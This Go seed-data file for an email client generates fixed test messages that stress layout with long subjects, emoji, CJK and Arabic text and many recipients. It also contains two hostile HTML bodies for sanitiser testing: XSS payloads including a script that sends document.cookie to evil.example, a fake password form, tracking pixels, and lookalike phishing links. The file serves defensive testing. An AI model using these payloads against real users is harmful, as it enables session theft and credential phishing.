package seed

import (
	"fmt"
	"strings"
	"time"
)

// fixedMessages adds the messages every corpus contains: rows that stress layout and parsing
// (12 §10 stress data), and a few hostile HTML bodies for the sanitiser. Their subjects say so.
// The full MIME torture corpus for P1 lives in testdata/corpus, not here.
func (g *gen) fixedMessages() {
	days := func(n int) time.Time { return g.o.End.AddDate(0, 0, -n) }
	test := func(daysAgo int, from party, subject, text string) *draft {
		return g.add(&draft{kind: kindTest, date: days(daysAgo), from: from, to: []party{g.me}, subject: subject, text: text, flags: []string{}})
	}

	test(2, party{"Alexandra Konstantinopoulos-Vandenbroeck", "a.konstantinopoulos-vandenbroeck@very-long-domain-name-for-testing.example"},
		"Re: Re: Fwd: Re: Extremely long subject line that keeps going to prove that truncation works and does not push the date column out of the row or break the layout at any width",
		"Names and subjects over one hundred characters must truncate with an ellipsis and keep the date visible.\n")
	test(3, party{"Emma 🌸", "emma@mailbox.example"}, "🎉 Lunch tomorrow? 🍕🍕", "Emoji in subjects and names must align on the baseline. 🌸\n")
	test(4, party{"王小明", "xiaoming.wang@mailbox.example"}, "請確認發票 3 的付款日期", "請確認發票 3 的付款日期。CJK text without spaces must not overflow its row.\n")
	test(5, party{"خالد الراشد", "khaled@mailbox.example"}, "فاتورة رقم 3 – يرجى التأكيد", "يرجى تأكيد تاريخ الدفع. Right-to-left text keeps its own direction inside a left-to-right row.\n")
	test(6, party{"No Subject", "nobody@mailbox.example"}, "", "")
	test(7, party{"Bram Wouters", "bram.wouters@wouters-it.example"}, "[test] A very long single line", strings.Repeat("unbroken", 300)+"\n")

	// Sixty recipients.
	many := test(8, party{"Mailing Committee", "committee@club.example"}, "[test] Annual club meeting: sixty recipients",
		"Invitation to the annual meeting. The To header has sixty addresses.\n")
	many.to = []party{g.me}
	for i := 1; i < 60; i++ {
		many.to = append(many.to, party{fmt.Sprintf("Member %02d", i), fmt.Sprintf("member%02d@club.example", i)})
	}

	// A non-ASCII attachment name.
	u := test(9, party{"Lien Hermans", "lien.hermans@hermans-print.example"}, "[test] Rapport met bijlage", "Zie de bijlage.\n")
	u.atts = []attachment{{"Ünïcode rapport – 2025.pdf", "application/pdf", textPDF("Rapport", []string{"Jaarrapport 2025", "Totaal: € 1.234,00"})}}

	// Hostile HTML. None of this may execute, load, or navigate (12 §5).
	h1 := test(40, party{"Totally Legit Bank", "security@legit-bank.example"}, "[test] Hostile HTML: scripts, trackers and forms",
		"This message tests the HTML sanitiser. See the HTML part.\n")
	h1.html = `<html><head><meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/">
<style>body{background:url(https://evil.example/css.gif)} @import url(https://evil.example/x.css);</style></head><body>
<h2 onclick="alert(1)">Account notice</h2>
<script>document.location='https://evil.example/?c='+document.cookie</script>
<img src="https://evil.example/pixel.gif" onerror="alert(2)" width="1" height="1">
<img src=x onerror=alert(3)>
<a href="javascript:alert(4)">Click to verify</a>
<form action="https://evil.example/login" method="post"><input name="password" type="password"><button>Sign in</button></form>
<iframe src="https://evil.example/frame"></iframe>
<object data="https://evil.example/o.swf"></object>
<svg onload="alert(5)"><script>alert(6)</script></svg>
<p style="background:url(javascript:alert(7))">Styled</p>
</body></html>`

	h2 := test(41, party{"PayPaI Support", "support@paypa1-secure.example"}, "[test] Hostile HTML: link text does not match its destination",
		"Your account needs attention: https://www.paypal.com/verify\n")
	h2.html = `<html><body><p>Your account needs attention.</p>
<p><a href="https://paypa1-secure.example/verify">https://www.paypal.com/verify</a></p>
<p><a href="https://xn--pypal-4ve.example/login">Sign in to PayPal</a></p></body></html>`
}
